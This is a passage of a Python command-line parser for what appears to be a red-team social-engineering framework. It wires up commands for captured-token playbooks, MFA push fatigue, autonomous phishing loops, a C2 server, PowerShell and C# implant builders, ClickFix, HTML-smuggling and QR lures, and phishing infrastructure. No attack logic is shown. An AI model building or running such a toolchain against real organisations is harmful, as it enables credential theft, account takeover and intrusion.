    tsp = top_.add_subparsers(dest="tokenops_cmd")
    def tadd(name, fn, **kw):
        w = tsp.add_parser(name, **kw); w.set_defaults(func=fn); return w
    w = tadd("run", cmd_tokenops_run, help="run a post-capture playbook (dry-run unless --live)")
    w.add_argument("--token-id", type=int, required=True); w.add_argument("--playbook", required=True)
    w.add_argument("--authorization", default=""); w.add_argument("--live", action="store_true")
    w.add_argument("--set", action="append", default=[], help="steps.<idx>.<param>=value (JSON literal ok)")
    w.add_argument("--out", default=""); w.add_argument("--egress-proxy", default="")
    w.add_argument("--endpoint-base", default=""); w.add_argument("--graph-base", default=""); w.add_argument("--gmail-base", default="")
    w.add_argument("--client-secret-env", default="SEGF_OAUTH_CLIENT_SECRET")
    w = tadd("deliver", cmd_tokenops_deliver, help="one-shot trusted-channel delivery via a captured token")
    w.add_argument("--token-id", type=int, required=True)
    w.add_argument("--via", required=True, choices=["mail", "calendar", "teams", "sharepoint"])
    w.add_argument("--to", action="append", default=[]); w.add_argument("--subject", default="")
    w.add_argument("--body", default=""); w.add_argument("--body-html", default="")
    w.add_argument("--start", default=""); w.add_argument("--end", default="")
    w.add_argument("--drive-id", default=""); w.add_argument("--item-id", default="")
    w.add_argument("--message", default=""); w.add_argument("--role", default="read")
    w.add_argument("--authorization", default=""); w.add_argument("--live", action="store_true")
    w.add_argument("--egress-proxy", default=""); w.add_argument("--endpoint-base", default="")
    w.add_argument("--graph-base", default=""); w.add_argument("--gmail-base", default="")
    w.add_argument("--client-secret-env", default="SEGF_OAUTH_CLIENT_SECRET")

    fp = sub.add_parser("fatigue", help="Okta MFA push fatigue")
    fsp = fp.add_subparsers(dest="fatigue_cmd")
    w = fsp.add_parser("run"); w.set_defaults(func=cmd_fatigue_run)
    w.add_argument("--target-token", required=True); w.add_argument("--okta-domain", default="")
    w.add_argument("--base-url", default=""); w.add_argument("--count", type=int, default=5)
    w.add_argument("--interval", type=float, default=15.0); w.add_argument("--poll-timeout", type=float, default=30.0)
    w.add_argument("--egress-proxy", default=""); w.add_argument("--authorization", required=True)

    # autonomy (1.3 closed-loop operations)
    au = sub.add_parser("autonomy", help="autonomous closed-loop SE operations (FSM + critic + channel bus)")
    ausp = au.add_subparsers(dest="autonomy_cmd")
    def auadd(name, fn, **kw):
        q = ausp.add_parser(name, **kw); q.set_defaults(func=fn); return q
    q = auadd("init-thread", cmd_autonomy_init_thread, help="plan a thread for one target + objective")
    q.add_argument("--campaign", required=True); q.add_argument("--email", required=True)
    q.add_argument("--objective", required=True, choices=["device_code", "consent", "credential", "clickfix"])
    q.add_argument("--context", default=""); q.add_argument("--base-url", default="http://127.0.0.1:8080")
    q.add_argument("--sender-domain", default="it-service.example")
    q.add_argument("--device-client-id", default=""); q.add_argument("--consent-client-id", default="")
    q = auadd("run", cmd_autonomy_run, help="run the observe-plan-act loop (dry-run unless --live)")
    q.add_argument("--cycles", type=int, default=20); q.add_argument("--interval", type=float, default=60)
    q.add_argument("--live", action="store_true"); q.add_argument("--authorization", default="")
    q.add_argument("--base-url", default="http://127.0.0.1:8080"); q.add_argument("--sender-domain", default="it-service.example")
    q.add_argument("--from-addr", default=""); q.add_argument("--min-interval-minutes", type=float, default=240)
    q.add_argument("--smtp-host", default="127.0.0.1"); q.add_argument("--smtp-port", type=int, default=25)
    q.add_argument("--smtp-security", default="none", choices=["none", "starttls", "ssl"])
    q.add_argument("--smtp-user", default=""); q.add_argument("--smtp-password-env", default=""); q.add_argument("--helo", default="")
    q.add_argument("--dkim-key", default=""); q.add_argument("--dkim-selector", default="s1")
    q.add_argument("--imap-host", default=""); q.add_argument("--imap-user", default=""); q.add_argument("--imap-password-env", default="")
    q.add_argument("--chat-webhook-env", default="SEGF_CHAT_WEBHOOK"); q.add_argument("--teams-token-id", type=int, default=0)
    q.add_argument("--simulate", default="", help="JSON file of scripted inbound replies (lab)")
    q.add_argument("--device-client-id", default=""); q.add_argument("--device-provider", default="microsoft", choices=["microsoft", "google", "okta"])
    q.add_argument("--device-tenant", default="common"); q.add_argument("--device-okta-domain", default=""); q.add_argument("--device-endpoint-base", default="")
    q.add_argument("--consent-client-id", default=""); q.add_argument("--consent-redirect-uri", default="")
    auadd("status", cmd_autonomy_status, help="list threads for the engagement")
    q = auadd("thread", cmd_autonomy_thread, help="thread detail: facts, touches, events"); q.add_argument("--id", type=int, required=True)
    q = auadd("inject", cmd_autonomy_inject, help="inject a simulated inbound reply (classifies + transitions)")
    q.add_argument("--thread", type=int, required=True); q.add_argument("--text", required=True)
    q.add_argument("--channel", default="email"); q.add_argument("--from-addr", default="")
    q = auadd("abort", cmd_autonomy_abort, help="burn a persona/thread")
    q.add_argument("--thread", type=int, required=True); q.add_argument("--reason", default="operator abort")
    q = auadd("ingest-osint", cmd_autonomy_ingest_osint, help="run collectors + entity resolution into the store (schedule with cron/timer)")
    q.add_argument("--domain", required=True); q.add_argument("--github-org", default=""); q.add_argument("--github-repo", default="")
    q.add_argument("--scrape-url", default=""); q.add_argument("--max-pages", type=int, default=12)
    q = auadd("suggest", cmd_autonomy_suggest, help="trust-graph entry-point suggestions")
    q.add_argument("--top", type=int, default=10)

    # c2
    c2p = sub.add_parser("c2", help="command server")
    c2sp = c2p.add_subparsers(dest="c2_cmd")
    def c2add(name, fn, **kw):
        u = c2sp.add_parser(name, **kw); u.set_defaults(func=fn); return u
    u = c2add("serve", cmd_c2_serve)
    u.add_argument("--psk", required=True); u.add_argument("--engagement"); u.add_argument("--host", default="0.0.0.0")
    u.add_argument("--port", type=int, default=9443); u.add_argument("--interval", type=float, default=60)
    u.add_argument("--cert"); u.add_argument("--key")
    u.add_argument("--trust-proxy", action="store_true", help="honour X-Forwarded-For (Caddy in front)")
    u = c2add("dns-serve", cmd_c2_dns_serve)
    u.add_argument("--psk", required=True); u.add_argument("--engagement"); u.add_argument("--bind", default="0.0.0.0")
    u.add_argument("--port", type=int, default=53); u.add_argument("--interval", type=float, default=60)
    u.add_argument("--zone", default="", help="delegated tunnel zone, e.g. t.example.com")
    c2add("sessions", cmd_c2_sessions)
    u = c2add("task", cmd_c2_task); u.add_argument("session", type=int); u.add_argument("cmd", nargs="?"); u.add_argument("--file")
    u = c2add("tasks", cmd_c2_tasks); u.add_argument("session", type=int)

    x = add("beacon", cmd_beacon, help="implant (authorized test hosts only)")
    x.add_argument("--url", required=True); x.add_argument("--psk", required=True)
    x.add_argument("--interval", type=float, default=60); x.add_argument("--jitter", type=float, default=0.35)
    x.add_argument("--dns-zone", default=""); x.add_argument("--dns-server"); x.add_argument("--proxy", default="")
    x.add_argument("--kill-hours", type=float, default=0); x.add_argument("--state", default="")
    x.add_argument("--insecure", action="store_true"); x.add_argument("--once", action="store_true")

    bp = add("beacon-ps", cmd_beacon_ps, help="build the native PowerShell implant (.ps1)")
    bp.add_argument("--url", required=True, help="C2 base URL, e.g. https://cdn.example")
    bp.add_argument("--psk", default=""); bp.add_argument("--psk-env", default="")
    bp.add_argument("--out", required=True)
    bp.add_argument("--interval", type=float, default=60); bp.add_argument("--jitter", type=float, default=0.35)
    bp.add_argument("--kill-hours", type=float, default=0); bp.add_argument("--state", default="")

    bc = add("beacon-cs", cmd_beacon_cs, help="build the native C# implant (.cs, optionally compiled .exe)")
    bc.add_argument("--url", required=True, help="C2 base URL, e.g. https://cdn.example")
    bc.add_argument("--psk", default=""); bc.add_argument("--psk-env", default="")
    bc.add_argument("--out", required=True, help="output .cs source path")
    bc.add_argument("--exe", default="", help="also compile to this .exe via csc (Framework or dotnet SDK)")
    bc.add_argument("--csc", default="", help="explicit csc.exe path override")
    bc.add_argument("--interval", type=float, default=60); bc.add_argument("--jitter", type=float, default=0.35)
    bc.add_argument("--kill-hours", type=float, default=0)

    # lures
    lp = sub.add_parser("lures", help="lure artefacts")
    lsp = lp.add_subparsers(dest="lures_cmd")
    def ladd(name, fn, **kw):
        t = lsp.add_parser(name, **kw); t.set_defaults(func=fn); return t
    t = ladd("build", cmd_lures_build); t.add_argument("--out-dir", required=True); t.add_argument("--stager-url", required=True)
    t.add_argument("--host", default="files.example"); t.add_argument("--title", default="Invoice INV-2041")
    t.add_argument("--c2-url", default=""); t.add_argument("--psk", default=""); t.add_argument("--psk-env", default="")
    t.add_argument("--html-smuggle", action="store_true", help="also build single-file HTML smuggle carrying the ISO")
    t.add_argument("--clickfix-command", default="", help="also build ClickFix Verify.html carrying this cradle")
    t.add_argument("--quish-url", default="", help="also build QR-code quishing PDF/HTML pointing at this URL")
    t = ladd("stager", cmd_lures_stager); t.add_argument("url"); t.add_argument("--vbs", action="store_true"); t.add_argument("--amsi", action="store_true")
    t = ladd("clickfix", cmd_lures_clickfix, help="standalone fake-CAPTCHA ClickFix page"); t.add_argument("--command", required=True)
    t.add_argument("--out", required=True); t.add_argument("--os", default="windows", choices=["windows", "macos"]); t.add_argument("--title", default="Security verification")
    t = ladd("quish", cmd_lures_quish, help="QR-code quishing PDF/HTML lure"); t.add_argument("--url", required=True)
    t.add_argument("--out", required=True); t.add_argument("--format", default="pdf", choices=["pdf", "html"]); t.add_argument("--title", default="Shared document")
    t = ladd("serve", cmd_lures_serve, help="host a built bundle for cradle downloads"); t.add_argument("--dir", required=True)
    t.add_argument("--host", default="0.0.0.0"); t.add_argument("--port", type=int, default=8088)

    # dkim
    dp = sub.add_parser("dkim", help="DKIM keys")
    dsp = dp.add_subparsers(dest="dkim_cmd")
    s = dsp.add_parser("genkey"); s.set_defaults(func=cmd_dkim_genkey)
    s.add_argument("--domain", default="example.invalid"); s.add_argument("--selector", default="s1")
    s.add_argument("--bits", type=int, default=2048); s.add_argument("--out")

    # infra
    ip = sub.add_parser("infra", help="delivery infrastructure (operator-owned)")
    isp = ip.add_subparsers(dest="infra_cmd")
    def iadd(name, fn, **kw):
        q = isp.add_parser(name, **kw); q.set_defaults(func=fn); return q
    q = iadd("plan", cmd_infra_plan)
    q.add_argument("domain"); q.add_argument("--ip", default=""); q.add_argument("--selector", default="s1")
    q.add_argument("--out-dir", required=True); q.add_argument("--landing-domain"); q.add_argument("--aitm-domain")
    q.add_argument("--c2-domain"); q.add_argument("--email")
    q = iadd("health", cmd_infra_health); q.add_argument("domain")
    q.add_argument("--landing-domain"); q.add_argument("--c2-domain")
    q.add_argument("--landing-port", type=int, default=8080); q.add_argument("--c2-port", type=int, default=9443)
    q.add_argument("--min-age-days", type=int, default=0, help="flag domains younger than this (RDAP)")
    q = iadd("certify", cmd_infra_certify, help="obtain a Let's Encrypt cert via certbot (on the VPS)")
    q.add_argument("domain"); q.add_argument("--email", default="")
    q.add_argument("--method", default="standalone", choices=["standalone", "webroot", "dns"])
    q.add_argument("--dns-plugin", default="")
    q = iadd("deploy", cmd_infra_deploy, help="write Caddyfile + systemd units + install/teardown scripts")
    q.add_argument("domain"); q.add_argument("--ip", default=""); q.add_argument("--selector", default="s1")
    q.add_argument("--out-dir", required=True); q.add_argument("--landing-domain"); q.add_argument("--aitm-domain")
    q.add_argument("--c2-domain"); q.add_argument("--email"); q.add_argument("--campaign"); q.add_argument("--upstream", default="")

    # report / stats
    x = add("report", cmd_report, help="generate an engagement report")
    x.add_argument("--engagement", required=True); x.add_argument("--out"); x.add_argument("--json-out"); x.add_argument("--graph-dir")
    add("stats", cmd_stats, help="print funnel totals for the --scope engagement")

    return p


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if not hasattr(args, "func"):
        parser.print_help()
        return 2
    try:
        return int(args.func(args) or 0)
    except ScopeError as exc:
        print(f"scope: {exc}", file=sys.stderr)
        log().error("cli", str(exc))
        return 3
    except KeyboardInterrupt:
        return 130


if __name__ == "__main__":
    sys.exit(main())
